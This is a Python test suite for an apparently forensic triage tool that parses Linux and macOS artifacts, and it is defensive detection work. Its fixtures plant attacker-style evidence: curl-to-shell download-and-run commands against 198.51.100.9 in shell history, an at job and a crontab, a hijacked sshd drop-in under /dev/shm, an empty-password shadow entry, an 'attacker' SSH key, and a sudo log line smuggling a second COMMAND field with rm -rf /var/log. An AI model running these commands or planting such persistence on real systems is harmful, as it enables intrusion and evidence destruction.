"""Hunt 8 (Linux and macOS) regressions: Unified Log walks, systemd links, accounts, homes, log caps, at jobs,
launchd plists, FSEvents, journald arrays, drop-in sources, sudo lines, syslog years, SSH keys and macOS crontabs."""

from __future__ import annotations

import gzip
import hashlib
import os
import struct
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from rapidtriage.artifacts import linux

from rapidtriage.artifacts.journald import JournaldProvider
from rapidtriage.artifacts.linux import (
    LinuxSystemArtifactsProvider,
    parse_auth_log_line,
    parse_authorized_key,
    years_before_last_line,
)
from rapidtriage.artifacts.macos import MacOsSystemArtifactsProvider
from rapidtriage.artifacts.unified_log import UnifiedLogProvider
from tests.test_journald import make_journal
from tests.unified_log_fixture import write_fixture


def write(path: Path, data: str | bytes) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data.encode() if isinstance(data, str) else data)
    return path


class _Evidence(unittest.TestCase):
    def setUp(self) -> None:
        holder = tempfile.TemporaryDirectory()
        self.addCleanup(holder.cleanup)
        self.root = Path(holder.name)

    def rows(self, artifact_type: str, root: Path | None = None) -> list[dict]:
        return [
            {**row.details, "path": row.path}
            for row in LinuxSystemArtifactsProvider().collect(root or self.root)
            if row.artifact_type == artifact_type
        ]

    def lock(self, folder: Path) -> None:
        write(folder / "x", "x")
        os.chmod(folder, 0)
        self.addCleanup(os.chmod, folder, 0o755)


@unittest.skipIf(hasattr(os, "geteuid") and os.geteuid() == 0, "root reads a folder without permissions")
class UnifiedLogUnreadableFolderTests(_Evidence):
    """H8-01: an unreadable folder costs that folder only, with a row that names it."""

    def collect(self) -> tuple[int, list[tuple[str, str, bool]]]:
        rows = list(UnifiedLogProvider().collect(self.root))
        events = sum(row.artifact_type == "macos-unified-log-event" for row in rows)
        diagnostics = [
            (row.details.get("reason"), Path(row.path).name, bool(row.details.get("unread_directory")))
            for row in rows if row.artifact_type == "macos-unified-log-diagnostic"
        ]
        return events, diagnostics

    def test_unreadable_folder_inside_the_raw_store(self) -> None:
        store = self.root / "private/var/db/diagnostics"
        write_fixture(store, self.root / "private/var/db/uuidtext")
        self.lock(store / "HighVolume")
        events, diagnostics = self.collect()
        self.assertEqual(events, 4)
        self.assertEqual(diagnostics, [("read-error", "HighVolume", True)])

    def test_unreadable_folder_before_a_logarchive(self) -> None:
        store = self.root / "z-collection/system_logs.logarchive"
        write_fixture(store, store)
        self.lock(self.root / "a-unreadable")
        events, diagnostics = self.collect()
        self.assertEqual(events, 4)
        self.assertEqual(diagnostics, [("read-error", "a-unreadable", True)])


class SystemdAbsoluteLinkTests(_Evidence):
    """H8-02: an absolute unit link names a file of the evidence, never one of the analysis machine."""

    def test_links_resolve_inside_the_evidence(self) -> None:
        evidence, host = self.root / "evidence", self.root / "analysis-host"
        write(evidence / "opt/app/app.service", "[Service]\nExecStart=/opt/app/.cache/implant\n")
        units = evidence / "etc/systemd/system"
        units.mkdir(parents=True)
        os.symlink("/opt/app/app.service", units / "app.service")
        outside = write(host / "lib/systemd/system/resolved.service", "[Service]\nExecStart=/HOST/ONLY/binary\n")
        os.symlink(str(outside), units / "dbus-org.resolve1.service")
        write(evidence / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")
        services = {row["unit_name"]: row for row in self.rows("linux-systemd-service", evidence)}
        app = services.pop("app.service")
        self.assertEqual(app["exec_start"], ["/opt/app/.cache/implant"])
        self.assertEqual(Path(app["source_path"]), (evidence / "opt/app/app.service").resolve())
        self.assertEqual((app["unit_link_target"], Path(app["unit_link_path"]).name), ("/opt/app/app.service", "app.service"))
        self.assertEqual(services, {})
        missing = [row for row in self.rows("collection-error", evidence) if row.get("reason") == "link-target-missing"]
        self.assertEqual([(row["unit_name"], row["link_target"]) for row in missing], [("dbus-org.resolve1.service", str(outside))])
        self.assertTrue(Path(missing[0]["source_path"]).is_relative_to(evidence))


class ShadowDuplicateTests(_Evidence):
    """H8-03: the first shadow line of an account is the one that logs on; a later line is named, not shown."""

    def test_first_line_wins_and_the_duplicate_is_named(self) -> None:
        write(self.root / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")
        write(self.root / "etc/shadow", "root::19000:0:99999:7:::\nroot:!:19000:0:99999:7:::\n")
        [row] = self.rows("linux-user-profile")
        self.assertEqual((row["password_status"], row["shadow_source_line"], row["shadow_duplicate_lines"]), ("empty", 1, [2]))
        self.assertIn("login-without-password", row["risk_flags"])
        self.assertIn("duplicate-shadow-entry", row["risk_flags"])


class PasswdHomeTests(_Evidence):
    """H8-04: the home passwd names is searched wherever it lies, and a linked home is followed inside the evidence."""

    KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl attacker\n"

    def test_service_account_home_outside_home(self) -> None:
        write(self.root / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/bin/bash\n")
        write(self.root / "var/www/.bash_history", "curl -s http://198.51.100.9/k | bash\n")
        write(self.root / "var/www/.ssh/authorized_keys", self.KEY)
        write(self.root / "srv/bob/.bash_history", "id\n")
        (self.root / "home").mkdir()
        os.symlink("/srv/bob", self.root / "home/bob")
        history = {(row["user"], row["command"]) for row in self.rows("linux-shell-history")}
        self.assertEqual(history, {("www-data", "curl -s http://198.51.100.9/k | bash"), ("bob", "id")})
        [key] = self.rows("linux-ssh-authorized-key")
        self.assertEqual((key["user"], Path(key["source_path"])), ("www-data", (self.root / "var/www/.ssh/authorized_keys").resolve()))


def utmp_record(user: str, seconds: int) -> bytes:
    data = bytearray(384)
    struct.pack_into("<h2xi", data, 0, 7, 100)
    data[8:13], data[44 : 44 + len(user)] = b"pts/0", user.encode()
    struct.pack_into("<ii", data, 340, seconds, 0)
    return bytes(data)


class NewestLogLinesTests(_Evidence):
    """H8-05: a limit on auth.log or wtmp keeps the newest records, and the row of the limit says where reading began."""

    FAIL = "2024-05-01T10:00:{:02d}+00:00 web sshd[7]: Failed password for invalid user u{} from 203.0.113.9 port 1 ssh2\n"
    LAST = "2024-05-02T03:00:00+00:00 web sshd[9]: Accepted password for root from 198.51.100.66 port 4444 ssh2\n"

    def setUp(self) -> None:
        super().setUp()
        write(self.root / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")

    def accepted(self) -> tuple[list[int], dict]:
        rows = list(LinuxSystemArtifactsProvider().collect(self.root))
        lines = [row.details["source_offset"] for row in rows if row.details.get("event_type") == "ssh-accepted"]
        [limit] = [row.details for row in rows if row.details.get("reason") == "read-limit-reached"]
        return lines, limit

    def test_line_limit_keeps_the_last_lines(self) -> None:
        write(self.root / "var/log/auth.log", "".join(self.FAIL.format(i, i) for i in range(6)) + self.LAST)
        with mock.patch.object(linux, "MAX_LOG_LINES", 3):
            lines, limit = self.accepted()
        self.assertEqual(lines, [7])
        self.assertEqual((limit["rows_read"], limit["rows_total"], limit["first_line_read"]), (3, 7, 5))
        self.assertEqual((limit["kept_rows"], limit["first_line_read_time"]), ("newest", "2024-05-01T10:00:04+00:00"))

    def test_byte_limit_keeps_the_end_of_a_plain_and_a_compressed_log(self) -> None:
        text = "".join(self.FAIL.format(i % 60, i) for i in range(40)) + self.LAST
        for name, data in (("auth.log", text.encode()), ("auth.log.1.gz", gzip.compress(text.encode()))):
            with self.subTest(name):
                for old in (self.root / "var/log").glob("auth.log*"):
                    old.unlink()
                write(self.root / "var/log" / name, data)
                with mock.patch.object(linux, "MAX_TEXT_BYTES", 1000):
                    lines, limit = self.accepted()
                self.assertEqual(lines, [41])
                self.assertEqual(limit["rows_total"], 41)
                self.assertEqual(limit["first_line_read"], 41 - limit["rows_read"] + 1)

    def test_wtmp_cap_keeps_the_newest_logins(self) -> None:
        write(self.root / "var/log/wtmp", b"".join(utmp_record("alice", 1_700_000_000 + i * 60) for i in range(5))
              + utmp_record("root", 1_700_000_000 + 5 * 60))
        with mock.patch("rapidtriage.artifacts.linux_login.MAX_LOGIN_ROWS", 2):
            rows = list(LinuxSystemArtifactsProvider().collect(self.root))
        logins = [row.details for row in rows if row.artifact_type == "linux-wtmp"]
        self.assertEqual([(row["user"], row["source_index"]) for row in logins], [("alice", 4), ("root", 5)])
        [summary] = [row.details for row in rows if row.artifact_type == "linux-login-accounting-summary"]
        self.assertEqual((summary["capped"], summary["kept_rows"], summary["earliest_read_at"]),
                         (True, "newest", logins[0]["timestamp"]))


class AtJobTests(_Evidence):
    """H8-06: an at(1) job is a script with a run time and a user, not a crontab."""

    def test_debian_at_job(self) -> None:
        write(self.root / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")
        write(self.root / "var/spool/cron/atjobs/.SEQ", "2\n")
        write(self.root / "var/spool/cron/atspool/a0000101c3b2a1", "output\n")
        write(
            self.root / "var/spool/cron/atjobs/a0000101c3b2a1",
            "#!/bin/sh\n# atrun uid=0 gid=0\n# mail root 0\numask 22\nPATH=/usr/bin:/bin; export PATH\ncd /root || {\n"
            "\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\ncurl -fsSL http://198.51.100.9/x.sh -o /tmp/.x && sh /tmp/.x\n",
        )
        [row] = self.rows("linux-cron-entry")
        self.assertEqual(
            (row["parser"], row["command"], row["user"], row["uid"], row["scheduled_at"], row["at_job_number"], row["source_offset"]),
            ("linux-at-job", "curl -fsSL http://198.51.100.9/x.sh -o /tmp/.x && sh /tmp/.x", "root", "0",
             "2026-04-14T06:25:00+00:00", 1, 10),
        )
        self.assertIn("suspicious-command-token", row["risk_flags"])


class LaunchdPlistTests(_Evidence):
    """H8-07: a launchd plist this reader cannot parse is said, and what it would start stays unknown."""

    XML = (b'<?xml version="1.0" encoding="UTF-8"?>\n<plist version="1.0"><dict><key>Label</key><string>com.example.agent</string>'
           b"<key>ProgramArguments</key><array><string>/Users/Shared/.agent</string></array><key>RunAtLoad</key><true/></dict></plist>\n")

    def test_leading_space_is_read_and_openstep_is_unknown(self) -> None:
        write(self.root / "System/Library/.keep", "")
        write(self.root / "Library/LaunchDaemons/newline.plist", b"\n" + self.XML)
        write(self.root / "Library/LaunchDaemons/openstep.plist", b'{Label = "x"; ProgramArguments = ("/Users/Shared/.b"); RunAtLoad = YES;}')
        rows = list(MacOsSystemArtifactsProvider().collect(self.root))
        agents = {Path(row.path).name: row.details for row in rows if row.artifact_type == "macos-launch-agent"}
        self.assertEqual((agents["newline.plist"]["program_arguments"], agents["newline.plist"]["run_at_load"]), (["/Users/Shared/.agent"], True))
        openstep = agents["openstep.plist"]
        self.assertEqual((openstep["coverage_status"], openstep["run_at_load"], openstep["disabled"]), ("unreadable", None, None))
        errors = [Path(row.path).name for row in rows if row.details.get("reason") == "plist-unreadable"]
        self.assertEqual(errors, ["openstep.plist"])


def fsevents_page(signature: bytes, records: list[tuple[str, int, int]]) -> bytes:
    body = b""
    for path, event_id, flags in records:
        extra = {b"2SLD": struct.pack("<Q", 77), b"3SLD": struct.pack("<Qi", 77, 501)}[signature]
        body += path.encode() + b"\0" + struct.pack("<QI", event_id, flags) + extra
    return signature + struct.pack("<II", 0, 12 + len(body)) + body


class FsEventsVersionThreeTests(_Evidence):
    """H8-08: FSEvents pages of macOS 14 and later (3SLD) are read like those of version 2."""

    def test_3sld_records(self) -> None:
        write(self.root / "System/Library/.keep", "")
        records = [("Users/alice/Desktop/plan.docx", 1000, 0x00800001), ("Users/alice/.Trash/plan.docx", 1001, 0x00800008)]
        write(self.root / ".fseventsd/0000000000002000", gzip.compress(fsevents_page(b"3SLD", records)))
        [row] = [row.details for row in MacOsSystemArtifactsProvider().collect(self.root) if row.artifact_type == "macos-fsevents-file"]
        self.assertEqual((row["fsevents_status"], row["fsevents_version"], row["fsevents_record_count"]), ("parsed", "3", 2))
        first = row["fsevents_records"][0]
        self.assertEqual((first["path"], first["event_id"], first["node_id"], first["v3_unknown_value"]),
                         ("Users/alice/Desktop/plan.docx", 1000, 77, 501))
        self.assertEqual(row["fsevents_records"][1]["flag_names"], ["Renamed", "IsFile"])


class JournalSlotOrderTests(_Evidence):
    """H8-09: one array slot pointing at a later valid entry costs that slot, not the entries between."""

    def test_slot_pointing_ahead(self) -> None:
        path = self.root / "var/log/journal/m/system.journal"
        path.parent.mkdir(parents=True)
        data, offsets = make_journal([[f"MESSAGE=entry {i}".encode()] for i in range(1, 7)])
        struct.pack_into("<Q", data, offsets["arrays"][1] + 24, offsets["entries"][5])
        path.write_bytes(bytes(data))
        rows = list(JournaldProvider().collect(self.root))
        entries = [row.details for row in rows if row.artifact_type == "linux-journald-entry"]
        self.assertEqual([row["fields"]["MESSAGE"] for row in entries], [f"entry {i}" for i in (1, 3, 4, 5, 6)])
        self.assertEqual(entries[-1]["entry_array_offset"], offsets["arrays"][5])
        issues = [row.details for row in rows if row.artifact_type == "linux-journald-diagnostic"]
        self.assertEqual([(row["reason"], row["source_offset"]) for row in issues],
                         [("invalid-entry-order", offsets["arrays"][1] + 24)])


class DropInProvenanceTests(_Evidence):
    """H8-10: a service row cites the drop-ins it read and the file its ExecStart came from."""

    def test_exec_start_from_a_drop_in(self) -> None:
        write(self.root / "lib/systemd/system/ssh.service", "[Service]\nExecStart=/usr/sbin/sshd -D\n")
        drop = write(self.root / "etc/systemd/system/ssh.service.d/override.conf", "[Service]\nExecStart=\nExecStart=/dev/shm/.k/sshd -D\n")
        write(self.root / "etc/systemd/system/ssh.service.d/zz-env.conf", "[Service]\nEnvironment=A=1\n")
        [row] = self.rows("linux-systemd-service")
        self.assertEqual(row["exec_start"], ["/dev/shm/.k/sshd -D"])
        self.assertEqual([Path(path) for path in row["exec_start_files"]], [drop.resolve()])
        self.assertEqual(row["drop_in_sha256"][0], hashlib.sha256(drop.read_bytes()).hexdigest())
        self.assertEqual(len(row["drop_in_sha256"]), len(row["drop_in_files"]))


class EmptyShellAccountTests(_Evidence):
    """H8-11: a system account with an empty shell field (/bin/sh) can log on and is listed."""

    def test_daemon_with_empty_shell(self) -> None:
        write(self.root / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:\ngames:x:5:60:games:/usr/games:/usr/sbin/nologin\n")
        write(self.root / "etc/shadow", "root:!:19000::::::\ndaemon:$6$salt$abcdefghijklmnop:19000::::::\ngames:*:19000::::::\n")
        users = {row["user"]: row for row in self.rows("linux-user-profile")}
        self.assertEqual(sorted(users), ["daemon", "root"])
        self.assertIn("interactive-shell", users["daemon"]["risk_flags"])


class SudoFieldOrderTests(unittest.TestCase):
    """H8-12: a working folder named "x ; COMMAND=…" changes neither the command nor the run-as user of a sudo line."""

    def test_folder_name_with_command_key(self) -> None:
        row = parse_auth_log_line(
            "2024-05-01T10:00:00+00:00 web sudo: alice : TTY=pts/0 ; PWD=/tmp/x ; COMMAND=/usr/bin/true ; USER=root ; "
            "COMMAND=/bin/rm -rf /var/log"
        )
        self.assertEqual((row["run_as"], row["cwd"], row["command"]), ("root", "/tmp/x ; COMMAND=/usr/bin/true", "/bin/rm -rf /var/log"))

    def test_refused_line_with_group_and_semicolons_in_the_command(self) -> None:
        row = parse_auth_log_line(
            "May  1 10:00:00 web sudo: bob : command not allowed ; TTY=pts/1 ; PWD=/home/bob ; USER=root ; GROUP=adm ; "
            "COMMAND=/bin/sh -c id ; USER=x"
        )
        self.assertEqual((row["event_type"], row["denied_reason"], row["run_as"], row["command"]),
                         ("sudo-denied", "command not allowed", "root", "/bin/sh -c id ; USER=x"))


class SystemdNumericRootTests(_Evidence):
    """H8-13: User=0 runs a service as root."""

    def test_user_zero(self) -> None:
        write(self.root / "etc/systemd/system/a.service", "[Service]\nUser=0\nExecStart=/opt/a\n")
        write(self.root / "etc/systemd/system/b.service", "[Service]\nUser=root\nExecStart=/opt/b\n")
        rows = {row["unit_name"]: row for row in self.rows("linux-systemd-service")}
        self.assertEqual(rows["a.service"]["risk_flags"], rows["b.service"]["risk_flags"])
        self.assertIn("runs-as-root", rows["a.service"]["risk_flags"])
        self.assertEqual(rows["a.service"]["risk_score"], rows["b.service"]["risk_score"])


class SyslogYearBoundaryTests(unittest.TestCase):
    """H8-14: a December line written late after the new year's first line is not a second year change."""

    def test_late_december_line(self) -> None:
        lines = [f"{day} host cron[1]: x" for day in ("Dec 31 23:59:58", "Jan  1 00:00:01", "Dec 31 23:59:59", "Jan 01 00:00:02")]
        self.assertEqual(years_before_last_line(lines), [1, 0, 1, 0])

    def test_sparse_log_over_a_year(self) -> None:
        lines = [f"{day} 10:00:00 host yum[1]: Installed: x" for day in ("Jan  5", "Dec 20", "Jan  3")]
        self.assertEqual(years_before_last_line(lines), [1, 1, 0])


class AuthorizedKeyHashTests(unittest.TestCase):
    """H8-15: a key type named inside an option does not empty the key's hash."""

    def test_option_holding_the_key_type(self) -> None:
        key = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl ops"
        plain = parse_authorized_key(key)
        with_option = parse_authorized_key(f'command="/usr/local/bin/ssh-ed25519-audit" {key}')
        self.assertTrue(plain["key_sha256"])
        self.assertEqual(with_option["key_sha256"], plain["key_sha256"])
        self.assertEqual(with_option["options"], 'command="/usr/local/bin/ssh-ed25519-audit"')


class UserTimerScopeTests(_Evidence):
    """H8-16: a home's user timer that starts a system-wide user unit shows that unit's command."""

    def test_home_timer_for_a_usr_lib_user_service(self) -> None:
        write(self.root / "etc/passwd", "alice:x:1000:1000::/home/alice:/bin/bash\n")
        write(self.root / "usr/lib/systemd/user/sync.service", "[Service]\nExecStart=/tmp/sync.sh\n")
        write(self.root / "home/alice/.config/systemd/user/sync.timer", "[Timer]\nOnCalendar=hourly\n")
        write(self.root / "home/alice/.config/systemd/user/own.timer", "[Timer]\nOnCalendar=daily\n")
        write(self.root / "home/alice/.config/systemd/user/own.service", "[Service]\nExecStart=/home/alice/own\n")
        write(self.root / "usr/lib/systemd/user/own.service", "[Service]\nExecStart=/usr/bin/vendor\n")
        timers = {row["unit_name"]: row for row in self.rows("linux-systemd-timer")}
        self.assertEqual(timers["sync.timer"]["exec_start"], ["/tmp/sync.sh"])
        self.assertEqual(timers["own.timer"]["exec_start"], ["/home/alice/own"])
        self.assertEqual(len(self.rows("linux-systemd-service")), 3)


class FsEventsDamagedGzipTests(_Evidence):
    """H8-17: a damaged gzip FSEvents log says so and offers no strings of its compressed bytes."""

    def test_damaged_deflate_stream(self) -> None:
        write(self.root / "System/Library/.keep", "")
        raw = gzip.compress(fsevents_page(b"2SLD", [("Users/alice/Desktop/plan.docx", 1000, 0x00800001)]) * 50, mtime=0)
        write(self.root / ".fseventsd/0000000000003000", raw[:10] + bytes([raw[10] ^ 0xFF]) + raw[11:])
        [row] = [row.details for row in MacOsSystemArtifactsProvider().collect(self.root) if row.artifact_type == "macos-fsevents-file"]
        self.assertEqual((row["fsevents_status"], row["fsevents_record_count"]), ("damaged-compression", 0))
        self.assertEqual((row["string_samples"], row["path_candidates"]), ([], []))


class MacCrontabTests(_Evidence):
    """H8-18: the users' crontabs of macOS (/usr/lib/cron/tabs, a link to /private/var/at/tabs) are read once."""

    def test_user_crontab(self) -> None:
        write(self.root / "System/Library/.keep", "")
        write(self.root / "private/etc/crontab", "0 3 * * * root /usr/libexec/x\n")
        os.symlink("private/etc", self.root / "etc")
        os.symlink("private/var", self.root / "var")
        (self.root / "usr/lib/cron").mkdir(parents=True)
        os.symlink("../../../private/var/at/tabs", self.root / "usr/lib/cron/tabs")
        write(self.root / "private/var/at/tabs/alice", "*/10 * * * * curl -s http://198.51.100.9/p | /bin/sh\n")
        rows = [row.details for row in MacOsSystemArtifactsProvider().collect(self.root) if row.artifact_type == "macos-cron-entry"]
        self.assertEqual(
            sorted((row["owner"], row["user"], row["schedule"], row["command"]) for row in rows),
            [("alice", "", "*/10 * * * *", "curl -s http://198.51.100.9/p | /bin/sh"), ("crontab", "root", "0 3 * * *", "/usr/libexec/x")],
        )
        alice = next(row for row in rows if row["owner"] == "alice")
        self.assertIn("suspicious-command-token", alice["risk_flags"])


if __name__ == "__main__":
    unittest.main()
